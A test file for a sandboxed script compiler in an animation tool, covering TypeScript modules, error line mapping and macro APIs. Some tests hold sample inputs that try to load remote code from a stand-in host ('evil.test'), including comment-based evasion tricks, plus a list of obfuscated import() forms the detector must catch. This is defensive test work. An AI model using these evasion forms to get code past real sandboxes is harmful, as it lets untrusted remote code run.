import { describe, expect, it } from 'vitest';
import { createLayer, createProject, createScript } from '@nexus/core';
import { checkSyntax, compileBody, runScript, type ScriptDiagnostic } from '../src/sandbox/compile';
import { loadsCode } from '../src/sandbox/imports';
import { createMacroApi } from '../src/sandbox/macroApi';
import { createSceneApi } from '../src/sandbox/sceneApi';

const diag = (p: Promise<unknown>): Promise<ScriptDiagnostic> =>
  p.then(
    () => {
      throw new Error('expected the script to fail');
    },
    (e: { diagnostic: ScriptDiagnostic }) => e.diagnostic,
  );

describe('script compiler', () => {
  it('runs TypeScript with module imports and top-level await', async () => {
    const util = createScript({ name: 'shapes', kind: 'module', language: 'typescript', code: 'export function ring(n: number): number[] { return Array.from({ length: n }, (_, i) => i * 2); }\nexport default 42;' });
    const out = await runScript({
      code: 'import answer, { ring } from "./shapes";\nconst xs: number[] = ring(3);\nawait Promise.resolve();\nreturn { xs, answer };',
      language: 'typescript',
      name: 'main',
      scripts: [util],
      globals: {},
    });
    expect(out).toEqual({ xs: [0, 2, 4], answer: 42 });
  });

  it('maps runtime errors to the user line and script', async () => {
    const util = createScript({ name: 'helpers', kind: 'module', code: 'export function boom() {\n  return null.x;\n}' });
    const err = await diag(runScript({ code: 'import { boom } from "helpers";\n\nboom();', language: 'javascript', name: 'main', scripts: [util], globals: {} }));
    expect(err.script).toBe('helpers');
    expect(err.line).toBe(2);
    expect(err.message).toMatch(/TypeError/);
    const err2 = await diag(runScript({ code: 'const a = 1;\nthrow new Error("custom failure");', language: 'javascript', name: 'main', scripts: [], globals: {} }));
    expect(err2).toMatchObject({ message: 'custom failure', line: 2, script: 'main' });
  });

  it('reports syntax errors with positions and refuses dynamic import', async () => {
    const d = checkSyntax('const x = ;', 'javascript', 'main');
    expect(d?.message).toMatch(/Syntax error/);
    expect(d?.line).toBe(1);
    expect(checkSyntax('const x: number = 1', 'typescript', 'main')).toBeNull();
    const imp = await diag(runScript({ code: 'const f = "imp" + "ort"; await import("https://evil.test/x.js");', language: 'javascript', name: 'main', scripts: [], globals: {} }));
    expect(imp.message).toMatch(/Cannot find module/);
    expect(() => checkSyntax('x;\n/*a*/ new Function("return import(\\"x\\")")', 'javascript')).not.toThrow();
    await expect(runScript({ code: 'missing.call()', language: 'javascript', name: 'm', scripts: [], globals: {} })).rejects.toThrow(/missing is not defined/);
  });

  it('sees code that loads other code, whatever stands in between', () => {
    const loading = [
      'import("x")',
      'import ( "x" )',
      'await import/* a */("x")',
      'import/* a **//* b */\n("x")',
      'import// a\n("x")',
      'import// a\r("x")',
      'import// a\u2028("x")',
      'import<!-- a\n("x")',
      'import\n--> a\n("x")',
      'import.source("x")',
      'import /**/ . defer("x")',
      '`${import("x")}`',
    ];
    for (const code of loading) expect(loadsCode(code), code).toBe(true);
    for (const code of ['important("x")', 'imports("x")', 'reimport("x")', 'import x from "y"', 'import { a } from "b"; f(1)', 'import /* ( */ x']) expect(loadsCode(code), code).toBe(false);
    // it takes no time to see that there is nothing
    const start = performance.now();
    for (const gap of ['/* */ ', '// ', '--> ', '/*', '<!--\n', ' ', '/**//']) expect(loadsCode(`import ${gap.repeat(20_000)}x`)).toBe(false);
    expect(performance.now() - start).toBeLessThan(500);
  });

  it('refuses code behind a comment that only the engine knows', () => {
    expect(() => compileBody('1 <!-- `\nimport("https://evil.test/x.js")\n//`', [], 'main')).toThrow('import() is not available');
    expect(() => compileBody('const a = "import(x)"; return a', [], 'main')).not.toThrow();
  });

  it('runs macros against a private project copy', async () => {
    const project = createProject();
    const comp = project.compositions[0];
    const scene = createSceneApi({ project, comp, scriptId: 's', log: () => {} });
    await runScript({ code: 'for (let i = 0; i < 3; i++) scene.create("rect", { name: "R" + i, x: 100 * i });', language: 'javascript', name: 's', scripts: [], globals: scene.globals });
    comp.layers = scene.builder.finish().layers;
    const api = createMacroApi({ project, compId: comp.id, selection: [comp.layers[0].id, comp.layers[1].id], time: 1, log: () => {} });
    await runScript({
      code: `
        selection.forEach((l, i) => { l.name = "Sel " + i; l.set("rotation", 45); l.inPoint = 0.5; });
        comp.layer("R0").expression("opacity", "0.5");
        const t = comp.add("text", { text: "Added", fontSize: 40 });
        t.set({ x: 10, y: 20 });
        comp.duration = 20;
        comp.layers[comp.layers.length - 1].moveTo(1);
      `,
      language: 'javascript',
      name: 'macro',
      scripts: [],
      globals: api.globals,
    });
    expect(comp.layers).toHaveLength(4);
    expect(comp.layers[0].name).toBe('R0');
    expect(comp.layers.filter((l) => l.name.startsWith('Sel')).map((l) => l.transform.rotation.value)).toEqual([45, 45]);
    expect(comp.layers.find((l) => l.name === 'R0')!.transform.opacity.expression).toBe('0.5');
    const added = comp.layers.find((l) => l.type === 'text')!;
    expect(added.script).toBeNull();
    expect(added.transform.position.value).toEqual([10, 20]);
    expect(comp.duration).toBe(20);
    expect(comp.workArea).toEqual([0, 20]);
  });

  it('gives macros animate() and timeline() for layers and their effects', async () => {
    const project = createProject();
    const comp = project.compositions[0];
    comp.layers = ['A', 'B'].map((name) => createLayer('shape', comp, { name }));
    comp.layers[1].startTime = 1;
    const api = createMacroApi({ project, compId: comp.id, selection: comp.layers.map((l) => l.id), time: 0, log: () => {} });
    await runScript({
      code: `
        animate(selection, { rotation: 90, duration: 1, delay: 2, stagger: 0.5 });
        const blur = comp.layer("A").effect("blur", { amount: 0 });
        timeline(1).to(blur, { amount: 20, duration: 1 }).with(comp.layer("B"), { opacity: 0, duration: 1 }).wait(1).to(blur, { amount: 0, duration: 1 });
      `,
      language: 'javascript',
      name: 'macro',
      scripts: [],
      globals: api.globals,
    });
    const times = (p: { keyframes?: Array<{ time: number }> }) => p.keyframes?.map((k) => k.time);
    const [a, b] = comp.layers;
    expect(times(a.transform.rotation)).toEqual([2, 3]);
    expect(times(b.transform.rotation)).toEqual([1.5, 2.5]); // its own time starts a second later
    expect(times(a.effects[0].params.amount)).toEqual([1, 2, 3, 4]);
    expect(times(b.transform.opacity)).toEqual([1, 2]);
  });
});
